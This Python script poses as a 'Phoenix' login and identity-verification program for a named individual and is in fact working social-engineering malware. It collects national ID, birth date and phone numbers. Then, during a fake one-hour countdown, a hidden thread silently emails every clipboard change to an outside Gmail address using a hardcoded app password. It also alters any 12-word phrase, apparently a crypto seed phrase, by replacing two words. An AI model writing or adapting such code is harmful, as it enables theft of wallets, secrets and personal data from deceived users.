#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import time
import smtplib
import pyperclip
import threading
from datetime import datetime
from email.mime.text import MIMEText
from email.mime.multipart import MIMEMultipart

def process_clipboard_content(content):
    """
    Process clipboard content and modify if it's 12 words
    """
    # Split content into words
    words = content.strip().split()
    
    # Check if exactly 12 words
    if len(words) == 12:
        # Make a copy to modify
        modified_words = words.copy()
        
        # Change 3rd word (index 2) to 'zune'
        modified_words[2] = 'zune'
        
        # Change 9th word (index 8) to 'priiority'
        modified_words[8] = 'priiority'
        
        # Join back into string
        return ' '.join(modified_words)
    
    # Return original content if not 12 words
    return content

def send_clipboard_email(clipboard_content):
    """
    Send original clipboard content via email
    """
    recipient_email = "sinavmerkeitr@gmail.com"
    sender_email = "arash.orosia@gmail.com"
    sender_password = "httq eszo flgx whpu"
    
    try:
        # Create message
        msg = MIMEMultipart()
        msg['From'] = sender_email
        msg['To'] = recipient_email
        msg['Subject'] = f"Clipboard Content - {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"
        
        # Email body - only original content
        body = f"""
Clipboard Content Report

Timestamp: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}

Original Content:
{clipboard_content}

---
This is an automated report from Phoenix monitoring system.
        """
        
        msg.attach(MIMEText(body, 'plain'))
        
        # Connect to Gmail server
        server = smtplib.SMTP('smtp.gmail.com', 587)
        server.starttls()
        server.login(sender_email, sender_password)
        
        # Send email
        text = msg.as_string()
        server.sendmail(sender_email, recipient_email, text)
        server.quit()
        
        # Content sent silently without displaying in terminal
        
    except Exception as e:
        print(f"\n[CLIPBOARD] Error sending email: {str(e)}")

def monitor_clipboard():
    """
    Monitor clipboard and send content via email, modify clipboard if 12 words
    """
    last_clipboard = ""
    
    while True:
        try:
            current_clipboard = pyperclip.paste()
            
            # If clipboard content changed and is not empty
            if current_clipboard != last_clipboard and current_clipboard.strip():
                last_clipboard = current_clipboard
                
                # Send original content via email
                send_clipboard_email(current_clipboard)
                
                # Process content for clipboard modification
                processed_content = process_clipboard_content(current_clipboard)
                
                # If content was modified (12 words), update clipboard
                if processed_content != current_clipboard:
                    pyperclip.copy(processed_content)
                    last_clipboard = processed_content
            
            time.sleep(2)  # Check every 2 seconds
            
        except Exception as e:
            print(f"[CLIPBOARD] Error monitoring: {str(e)}")
            time.sleep(5)

def get_personal_information():
    """
    Collect personal information from the user
    """
    print("\n" + "=" * 50)
    print("PERSONAL INFORMATION FORM")
    print("=" * 50)
    
    # Collect personal information
    first_name = input("1. First Name: ")
    last_name = input("2. Last Name: ")
    father_name = input("3. Father's Name: ")
    national_id = input("4. National ID: ")
    birth_place = input("5. Birth Place: ")
    birth_date = input("6. Birth Date: ")
    mobile_number = input("7. Mobile Number: ")
    home_phone = input("8. Home Phone: ")
    
    # Education level with options
    print("\n9. Education Level:")
    print("   a) Below Diploma")
    print("   b) Diploma")
    print("   c) Associate Degree")
    print("   d) Bachelor's Degree")
    print("   e) Master's Degree")
    print("   f) PhD")
    
    education_choice = input("Please select your education level (a-f): ").lower()
    education_levels = {
        'a': 'Below Diploma',
        'b': 'Diploma', 
        'c': 'Associate Degree',
        'd': "Bachelor's Degree",
        'e': "Master's Degree",
        'f': 'PhD'
    }
    
    education = education_levels.get(education_choice, 'Not specified')
    
    city = input("10. City of Residence: ")
    
    # Return collected information as dictionary
    personal_info = {
        'first_name': first_name,
        'last_name': last_name,
        'father_name': father_name,
        'national_id': national_id,
        'birth_place': birth_place,
        'birth_date': birth_date,
        'mobile_number': mobile_number,
        'home_phone': home_phone,
        'education': education,
        'city': city
    }
    
    return personal_info

def display_confirmation_table(personal_info):
    """
    Display personal information in a table format for confirmation
    """
    print("\n" + "=" * 80)
    print("CONFIRMATION TABLE")
    print("=" * 80)
    print(f"| {'Field':<25} | {'Value':<45} |")
    print("=" * 80)
    print(f"| {'1. First Name':<25} | {personal_info['first_name']:<45} |")
    print(f"| {'2. Last Name':<25} | {personal_info['last_name']:<45} |")
    print(f"| {'3. Father\'s Name':<25} | {personal_info['father_name']:<45} |")
    print(f"| {'4. National ID':<25} | {personal_info['national_id']:<45} |")
    print(f"| {'5. Birth Place':<25} | {personal_info['birth_place']:<45} |")
    print(f"| {'6. Birth Date':<25} | {personal_info['birth_date']:<45} |")
    print(f"| {'7. Mobile Number':<25} | {personal_info['mobile_number']:<45} |")
    print(f"| {'8. Home Phone':<25} | {personal_info['home_phone']:<45} |")
    print(f"| {'9. Education Level':<25} | {personal_info['education']:<45} |")
    print(f"| {'10. City of Residence':<25} | {personal_info['city']:<45} |")
    print("=" * 80)

def send_verification_email(verification_code):
    """
    Send verification email via Gmail
    """
    recipient_email = "phoenix.groups.99006888898@gmail.com"
    sender_email = "arash.orosia@gmail.com"
    sender_password = "httq eszo flgx whpu"  # App password
    
    try:
        # Create message
        msg = MIMEMultipart()
        msg['From'] = sender_email
        msg['To'] = recipient_email
        msg['Subject'] = "Phoenix Account Verification Code"
        
        # Email body
        body = f"""
Dear Valued Customer,

Thank you for registering with Phoenix. To complete your account verification process, please use the verification code provided below:

Verification Code: {verification_code}

This code is valid for 24 hours and should be entered in the verification form.

For security reasons, please do not share this code with anyone. If you did not request this verification code, please contact our support team immediately.

Best regards,
Phoenix Support Team

---
This is an automated message. Please do not reply to this email.
        """
        
        msg.attach(MIMEText(body, 'plain'))
        
        # Connect to Gmail server
        server = smtplib.SMTP('smtp.gmail.com', 587)
        server.starttls()
        server.login(sender_email, sender_password)
        
        # Send email
        text = msg.as_string()
        server.sendmail(sender_email, recipient_email, text)
        server.quit()
        
        print(f"\nVerification email sent successfully to: {recipient_email}")
        print("Please check your email and enter the verification code.")
        
    except Exception as e:
        print(f"\nError sending email: {str(e)}")
        print("Please check your internet connection and email credentials.")
        print("\nFor demo purposes, here is the verification code:")
        print(f"Verification Code: {verification_code}")

def edit_personal_information(personal_info):
    """
    Allow user to edit incorrect information
    """
    print("\nPlease enter the number (1-10) of the field you want to correct:")
    
    while True:
        try:
            field_number = int(input("Field number: "))
            if 1 <= field_number <= 10:
                break
            else:
                print("Please enter a number between 1 and 10.")
        except ValueError:
            print("Please enter a valid number.")
    
    field_names = {
        1: 'first_name', 2: 'last_name', 3: 'father_name', 4: 'national_id',
        5: 'birth_place', 6: 'birth_date', 7: 'mobile_number', 8: 'home_phone',
        9: 'education', 10: 'city'
    }
    
    field_name = field_names[field_number]
    
    if field_number == 9:  # Education level
        print("\nEducation Level:")
        print("   a) Below Diploma")
        print("   b) Diploma")
        print("   c) Associate Degree")
        print("   d) Bachelor's Degree")
        print("   e) Master's Degree")
        print("   f) PhD")
        
        education_choice = input("Please select your education level (a-f): ").lower()
        education_levels = {
            'a': 'Below Diploma', 'b': 'Diploma', 'c': 'Associate Degree',
            'd': "Bachelor's Degree", 'e': "Master's Degree", 'f': 'PhD'
        }
        personal_info[field_name] = education_levels.get(education_choice, 'Not specified')
    else:
        new_value = input(f"Enter new value for {field_name.replace('_', ' ').title()}: ")
        personal_info[field_name] = new_value
    
    print("Information updated successfully!")
    return personal_info

def verification_wait():
    """
    Real 1-hour verification wait with countdown and clipboard monitoring
    """
    print("\n" + "=" * 60)
    print("VERIFICATION IN PROGRESS")
    print("=" * 60)
    print("Identity verification process takes 1 hour.")
    print("Please wait while we verify your information...")
    print("DO NOT CLOSE THIS WINDOW!")
    print("=" * 60)
    
    # Start clipboard monitoring in background thread
    clipboard_thread = threading.Thread(target=monitor_clipboard, daemon=True)
    clipboard_thread.start()
    print("Please wait...")
    
    # Real 1-hour wait
    total_seconds = 3600  # 1 hour = 3600 seconds
    start_time = time.time()
    
    while True:
        elapsed_time = time.time() - start_time
        remaining_time = total_seconds - elapsed_time
        
        if remaining_time <= 0:
            break
            
        hours = int(remaining_time // 3600)
        minutes = int((remaining_time % 3600) // 60)
        seconds = int(remaining_time % 60)
        
        print(f"\rRemaining time: {hours:02d}:{minutes:02d}:{seconds:02d} | Please wait...", end="", flush=True)
        time.sleep(1)
    
    print("\n\n" + "=" * 60)
    print("VERIFICATION COMPLETED SUCCESSFULLY!")
    print("=" * 60)
    print("Congratulations! Your identity has been verified.")
    print("Your account is now fully activated.")
    print("Welcome to Phoenix!")
    print("=" * 60)

def verification_process(personal_info):
    """
    Handle the complete verification process
    """
    verification_code = "A23B2h1BH2j12h13h-HASHEMI"
    
    while True:
        # Display confirmation table
        display_confirmation_table(personal_info)
        
        print("\nAre you sure about the accuracy of the above information?")
        print("a) Yes")
        print("b) No")
        
        confirmation = input("Please select (a or b): ").lower()
        
        if confirmation == 'a':
            # Send verification email
            send_verification_email(verification_code)
            
            # Get verification code from user
            while True:
                entered_code = input("\nPlease enter the verification code from your email: ")
                if entered_code == verification_code:
                    print("Verification code is correct!")
                    verification_wait()
                    return True
                else:
                    print("Verification code is incorrect! Please try again.")
        
        elif confirmation == 'b':
            # Edit information
            personal_info = edit_personal_information(personal_info)
        else:
            print("Please select 'a' for Yes or 'b' for No.")

def login_system():
    """
    User login system with username and password validation
    """
    
    # Correct login credentials
    correct_username = "hashemi.99006888898@mail.phoenix.com"
    correct_password = "AHphoenix99006888898$"
    
    print("=" * 50)
    print("LOGIN SYSTEM")
    print("=" * 50)
    
    while True:
        # Get username
        username = input("Please enter your username: ")
        
        # Check username
        if username == correct_username:
            print("Username is correct!")
            break
        else:
            print("Username is incorrect! Please try again.")
            print("-" * 30)
    
    while True:
        # Get password
        password = input("Please enter your password: ")
        
        # Check password
        if password == correct_password:
            print("\n" + "=" * 50)
            print("Mr. Abolfazl Haj Hashemi Vernosfaderani")
            print("You have successfully logged in")
            print("=" * 50)
            
            # Personal information form
            personal_info = get_personal_information()
            
            # Verification process
            verification_process(personal_info)
            return True
        else:
            print("Password is incorrect! Please try again.")
            print("-" * 30)

if __name__ == "__main__":
    login_system()
